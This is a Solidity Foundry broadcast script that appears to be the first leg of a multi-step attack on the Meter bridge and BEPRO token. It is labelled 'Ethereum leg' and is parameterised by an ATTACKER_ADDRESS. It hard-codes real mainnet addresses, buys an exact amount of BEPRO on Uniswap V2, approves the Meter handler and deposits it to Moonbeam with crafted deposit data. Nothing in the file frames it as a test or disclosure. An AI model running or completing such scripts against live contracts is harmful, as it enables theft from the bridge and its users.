// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function startBroadcast() external;
    function stopBroadcast() external;
    function envUint(string calldata) external view returns (uint256);
    function envAddress(string calldata) external view returns (address);
}

interface IERC20 {
    function approve(address, uint256) external returns (bool);
    function balanceOf(address) external view returns (uint256);
}

interface IUniswapV2Router {
    function swapETHForExactTokens(uint256 amountOut, address[] calldata path, address to, uint256 deadline)
        external
        payable
        returns (uint256[] memory amounts);
    function getAmountsIn(uint256 amountOut, address[] calldata path) external view returns (uint256[] memory amounts);
}

interface IMeterBridge {
    function getFee(uint8 destinationDomainID) external view returns (uint256);
    function deposit(uint8 destinationDomainID, bytes32 resourceID, bytes calldata depositData, bytes calldata feeData)
        external
        payable;
}

/// @notice Ethereum leg: buy exact N BEPRO on Uniswap V2, approve Meter handler, deposit to Moonbeam (domain 9).
/// Env: ATTACKER_ADDRESS, BEPRO_AMOUNT (wei), MAX_ETH_IN_WEI (swap input cap; refunded excess), ETH_RPC_URL.
contract Step1_BuyAndBridgeBepro {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant BEPRO_ETH = 0xCF3C8Be2e2C42331Da80EF210e9B1b307C03d36A;
    address constant V2_ROUTER = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
    address constant METER_HANDLER = 0xEa31ca828F53A41bA2864FA194bb8A2d3f11C0C0;
    address constant METER_BRIDGE = 0xa7E2cE557980618253D9dafdEDb27ecCe2F82167;
    bytes32 constant BEPRO_RID = 0x0000000000000000000000cF3c8bE2e2c42331Da80ef210e9b1b307c03d36a01;
    uint8 constant DEST_MOONBEAM = 9;

    function run() external {
        address attacker = vm.envAddress("ATTACKER_ADDRESS");
        uint256 n = vm.envUint("BEPRO_AMOUNT");
        uint256 maxEthIn = vm.envUint("MAX_ETH_IN_WEI");
        uint256 deadline = block.timestamp + 900;

        address[] memory path = new address[](2);
        path[0] = WETH;
        path[1] = BEPRO_ETH;
        uint256[] memory need = IUniswapV2Router(V2_ROUTER).getAmountsIn(n, path);
        require(maxEthIn >= need[0], "MAX_ETH_IN_WEI below getAmountsIn");

        vm.startBroadcast();
        IUniswapV2Router(V2_ROUTER).swapETHForExactTokens{value: maxEthIn}(n, path, attacker, deadline);
        require(IERC20(BEPRO_ETH).balanceOf(attacker) >= n, "BEPRO balance < n");
        IERC20(BEPRO_ETH).approve(METER_HANDLER, n);
        uint256 fee = IMeterBridge(METER_BRIDGE).getFee(DEST_MOONBEAM);
        IMeterBridge(METER_BRIDGE).deposit{value: fee}(DEST_MOONBEAM, BEPRO_RID, abi.encode(n), "");
        vm.stopBroadcast();
    }
}
